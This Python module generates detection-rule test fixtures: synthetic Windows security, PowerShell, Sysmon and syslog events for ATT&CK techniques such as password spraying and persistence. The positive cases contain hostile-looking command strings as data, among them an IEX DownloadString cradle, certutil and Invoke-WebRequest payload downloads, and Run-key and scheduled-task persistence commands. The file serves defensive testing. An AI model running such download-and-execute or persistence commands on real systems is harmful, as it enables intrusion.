"""Phase 1 ATT&CK fixtures: ``tests/fixtures/attacks/<rule_id>/{positive,benign}.json``.

Each fixture is a list of compact event specs plus an expectation. ``load_events`` turns
the specs into real collector payloads (event XML, syslog lines, watcher dicts) and runs
them through ``parse_record``, so fixtures exercise the parsers *and* the rules.

    {"expect": {"rule_id": "...", "count": 1, "severity": "HIGH", "techniques": ["T1110.003"]},
     "events": [{"kind": "windows", "t": 0, "event_id": 4625, "channel": "Security", "data": {...}}, ...]}

``python -m tests.attack_fixtures`` rewrites the JSON files from ``SPECS`` below.
"""
from __future__ import annotations

import html
import json
import time
from pathlib import Path
from typing import Any

from src.core.models import LogEvent
from src.engines.parsers import RawRecord, parse_record

FIXTURES = Path(__file__).parent / "fixtures" / "attacks"
T0 = 1_800_000_000.0          # 2027-01-15 (UTC): fixed, so replays are deterministic
SEC = "Security"
PS = "Microsoft-Windows-PowerShell/Operational"
SYSMON = "Microsoft-Windows-Sysmon/Operational"
PROVIDERS = {SEC: "Microsoft-Windows-Security-Auditing", PS: "Microsoft-Windows-PowerShell",
             SYSMON: "Microsoft-Windows-Sysmon"}


def _stamp(ts: float) -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(ts)) + f".{int(round(ts * 1000)) % 1000:03d}0000Z"


def win_xml(spec: dict[str, Any], record: int) -> str:
    ch = spec.get("channel", SEC)
    data = "".join(f"<Data Name='{k}'>{html.escape(str(v), quote=False)}</Data>"
                   for k, v in spec.get("data", {}).items())
    return ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
            f"<Provider Name='{PROVIDERS.get(ch, 'Microsoft-Windows-Security-Auditing')}'/>"
            f"<EventID>{spec['event_id']}</EventID><Level>{spec.get('level', 0)}</Level>"
            f"<TimeCreated SystemTime='{_stamp(T0 + spec.get('t', 0))}'/><EventRecordID>{record}</EventRecordID>"
            f"<Channel>{ch}</Channel><Computer>{spec.get('host', 'LAB-PC-04')}</Computer><Security/></System>"
            f"<EventData>{data}</EventData></Event>")


def to_record(spec: dict[str, Any], i: int) -> RawRecord:
    kind = spec["kind"]
    if kind == "windows":
        return RawRecord(kind="windows", payload=win_xml(spec, 1000 + i), channel=spec.get("channel", SEC))
    if kind == "linux":
        return RawRecord(kind="linux", payload=spec["line"], channel="auth.log")
    if kind == "file":
        return RawRecord(kind="file", channel="watchdog", host=spec.get("host", "LAB-PC-04"),
                         payload={"event": "created", "path": spec["path"], "size": spec.get("size", 2048),
                                  "ts": T0 + spec.get("t", 0), "user": spec.get("user", "j.doe")})
    raise ValueError(f"unknown fixture kind {kind!r}")


def load_events(fixture: dict[str, Any]) -> list[LogEvent]:
    out = []
    for i, spec in enumerate(fixture["events"]):
        ev = parse_record(to_record(spec, i))
        if ev is not None:
            out.append(ev)
    return out


def load_fixture(rule_id: str, kind: str) -> dict[str, Any]:
    return json.loads((FIXTURES / rule_id / f"{kind}.json").read_text(encoding="utf-8"))


def all_rule_ids() -> list[str]:
    return sorted(p.name for p in FIXTURES.iterdir() if p.is_dir())


# ------------------------------------------------------------------------------------------ specs
def _fail(t: float, user: str, ip: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4625,
            "data": {"TargetUserName": user, "IpAddress": ip, "LogonType": "3", "SubStatus": "0xc000006a",
                     "ProcessId": "0x2a4", "ProcessName": "C:\\Windows\\System32\\lsass.exe"}}


def _logon(t: float, user: str, ip: str, logon_id: str, logon_type: str = "3") -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4624,
            "data": {"TargetUserName": user, "IpAddress": ip, "LogonType": logon_type, "TargetLogonId": logon_id,
                     "ProcessId": "0x0", "ProcessName": "-"}}


def _priv(t: float, user: str, logon_id: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4672,
            "data": {"SubjectUserName": user, "SubjectLogonId": logon_id, "PrivilegeList": "SeDebugPrivilege"}}


def _proc(t: float, image: str, cmd: str, parent: str = "C:\\Windows\\explorer.exe") -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4688,
            "data": {"SubjectUserName": "j.doe", "NewProcessId": "0x1f4c", "NewProcessName": image,
                     "CommandLine": cmd, "ParentProcessName": parent}}


def _script(t: float, text: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4104, "channel": PS, "level": 5,
            "data": {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": text,
                     "ScriptBlockId": "6e2a5a0c-1111-4a2b-9c3d-0123456789ab"}}


def _task(t: float, name: str, command: str) -> dict[str, Any]:
    content = ("<?xml version='1.0' encoding='UTF-16'?><Task><Actions Context='Author'><Exec>"
               f"<Command>{command}</Command></Exec></Actions></Task>")
    return {"kind": "windows", "t": t, "event_id": 4698,
            "data": {"SubjectUserName": "j.doe", "TaskName": name, "TaskContent": content}}


def _b64(script: str) -> str:
    import base64
    return base64.b64encode(script.encode("utf-16-le")).decode()


STARTUP = "C:\\Users\\j.doe\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"

SPECS: dict[str, dict[str, Any]] = {
    "BRUTE_FORCE_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1110.001"]},
                     [_fail(i * 4, "j.doe", "10.0.0.50") for i in range(5)]),
        "benign": ({"count": 0}, [_fail(i * 30, "j.doe", "10.0.0.50") for i in range(4)]),
    },
    "PASSWORD_SPRAY_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1110.003"]},
                     [_fail(i * 30, u, "10.0.0.60") for i, u in
                      enumerate(["j.doe", "m.chen", "a.hassan", "svc_backup", "y.rabie"])]),
        "benign": ({"count": 0}, [_fail(i * 30, u, f"10.0.0.{61 + i}") for i, u in
                                  enumerate(["j.doe", "m.chen", "a.hassan", "svc_backup", "y.rabie"])]),
    },
    "VALID_ACCOUNT_SEQ_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1078", "T1110"]},
                     [_fail(i * 4, "j.doe", "10.0.0.70") for i in range(5)] + [_logon(80, "j.doe", "10.0.0.70", "0x51")]),
        "benign": ({"count": 0}, [_fail(i * 4, "j.doe", "10.0.0.70") for i in range(5)]
                   + [_logon(80, "j.doe", "10.0.0.71", "0x52")]),
    },
    "PRIV_LOGON_NEW_SRC_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1078"]},
                     [_logon(0, "j.admin", "10.0.0.80", "0x111"), _priv(0, "j.admin", "0x111"),
                      _priv(25 * 3600, "j.admin", "0x222"), _logon(25 * 3600, "j.admin", "10.0.0.81", "0x222")]),
        "benign": ({"count": 0}, [_logon(0, "j.admin", "10.0.0.80", "0x111"), _priv(0, "j.admin", "0x111"),
                                  _logon(3600, "j.admin", "10.0.0.82", "0x333"), _priv(3600, "j.admin", "0x333"),
                                  _logon(25 * 3600, "j.admin", "10.0.0.80", "0x222"),
                                  _priv(25 * 3600, "j.admin", "0x222")]),
    },
    "ENCODED_PS_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1059.001", "T1027"]},
                     [_proc(0, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                            f"powershell.exe -NoP -enc {_b64('Write-Output hello-from-fixture')}")]),
        "benign": ({"count": 0}, [_proc(0, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                                        'powershell.exe -NoProfile -Command "Get-Date"')]),
    },
    "SIGMA_PS_CRADLE_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1059.001"]},
                     [_script(0, "IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/stage.ps1')")]),
        "benign": ({"count": 0}, [_script(0, "$r = Invoke-WebRequest -Uri http://intranet/status -UseBasicParsing; "
                                             "Write-Host 'complex check' $r.StatusCode")]),
    },
    "SIGMA_OFFICE_SHELL_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1059", "T1204.002"]},
                     [{"kind": "windows", "t": 0, "event_id": 1, "channel": SYSMON, "level": 4,
                       "data": {"ProcessId": "4242", "Image": "C:\\Windows\\System32\\cmd.exe",
                                "CommandLine": "cmd.exe /c whoami",
                                "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                                "User": "LAB\\j.doe"}}]),
        "benign": ({"count": 0}, [{"kind": "windows", "t": 0, "event_id": 1, "channel": SYSMON, "level": 4,
                                   "data": {"ProcessId": "4243", "Image": "C:\\Windows\\System32\\cmd.exe",
                                            "CommandLine": "cmd.exe /c dir",
                                            "ParentImage": "C:\\Windows\\explorer.exe", "User": "LAB\\j.doe"}}]),
    },
    "SIGMA_SCHTASK_4698_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1053.005"]},
                     [_task(0, "\\Updater", "C:\\Users\\j.doe\\AppData\\Local\\Temp\\u.exe")]),
        "benign": ({"count": 0}, [_task(0, "\\Microsoft\\Windows\\UpdateOrchestrator\\Reboot",
                                        "C:\\Windows\\system32\\MusNotification.exe")]),
    },
    "SIGMA_SCHTASKS_CREATE_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1053.005"]},
                     [_proc(0, "C:\\Windows\\System32\\schtasks.exe",
                            "schtasks /create /tn CerberusFixture /tr calc.exe /sc onlogon")]),
        "benign": ({"count": 0}, [_proc(0, "C:\\Windows\\System32\\schtasks.exe",
                                        "schtasks /query /tn CerberusFixture")]),
    },
    "SIGMA_CRONTAB_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1053.003"]},
                     [{"kind": "linux", "line": "Jan 15 08:00:00 ubuntu-node-01 crontab[4242]: (deploy) REPLACE (deploy)"}]),
        "benign": ({"count": 0},
                   [{"kind": "linux", "line": "Jan 15 08:00:00 ubuntu-node-01 crontab[4243]: (deploy) LIST (deploy)"}]),
    },
    "SIGMA_RUNKEY_REG_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1547.001"]},
                     [_proc(0, "C:\\Windows\\System32\\reg.exe",
                            "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /t REG_SZ "
                            "/d C:\\Users\\Public\\u.exe /f")]),
        "benign": ({"count": 0}, [_proc(0, "C:\\Windows\\System32\\reg.exe",
                                        "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run")]),
    },
    "SIGMA_RUNKEY_PS_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1547.001"]},
                     [_script(0, "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' "
                                 "-Name upd -Value 'C:\\Users\\Public\\u.exe'")]),
        "benign": ({"count": 0}, [_script(0, "Get-ItemProperty -Path "
                                             "'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'")]),
    },
    "SIGMA_STARTUP_FILE_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1547.001"]},
                     [{"kind": "file", "t": 0, "path": STARTUP + "updater.lnk"}]),
        "benign": ({"count": 0}, [{"kind": "file", "t": 0, "path": STARTUP + "desktop.ini"}]),
    },
    "TEMP_EXEC_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1105", "T1204.002"]},
                     [{"kind": "file", "t": 0, "path": "C:\\Temp\\setup_fixture.exe"}]),
        "benign": ({"count": 0}, [{"kind": "file", "t": 0, "path": "C:\\Temp\\notes.txt"}]),
    },
    "SIGMA_DOWNLOAD_CMD_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1105"]},
                     [_proc(0, "C:\\Windows\\System32\\certutil.exe",
                            "certutil.exe -urlcache -split -f http://10.0.0.5/a.exe C:\\Users\\Public\\a.exe")]),
        "benign": ({"count": 0}, [_proc(0, "C:\\Windows\\System32\\certutil.exe",
                                        "certutil.exe -hashfile C:\\Users\\Public\\a.exe SHA256")]),
    },
    "SIGMA_PS_DOWNLOAD_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1105"]},
                     [_script(0, "Invoke-WebRequest -Uri http://10.0.0.5/a.exe -OutFile $env:TEMP\\a.exe")]),
        "benign": ({"count": 0}, [_script(0, "Invoke-WebRequest -Uri http://intranet/health -UseBasicParsing")]),
    },
}


def write_fixtures() -> None:
    for rule_id, kinds in SPECS.items():
        d = FIXTURES / rule_id
        d.mkdir(parents=True, exist_ok=True)
        for kind, (expect, events) in kinds.items():
            body = {"rule_id": rule_id, "expect": {"rule_id": rule_id, **expect}, "events": events}
            (d / f"{kind}.json").write_text(json.dumps(body, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")


if __name__ == "__main__":
    write_fixtures()
    print(f"wrote {sum(len(k) for k in SPECS.values())} fixtures under {FIXTURES}")
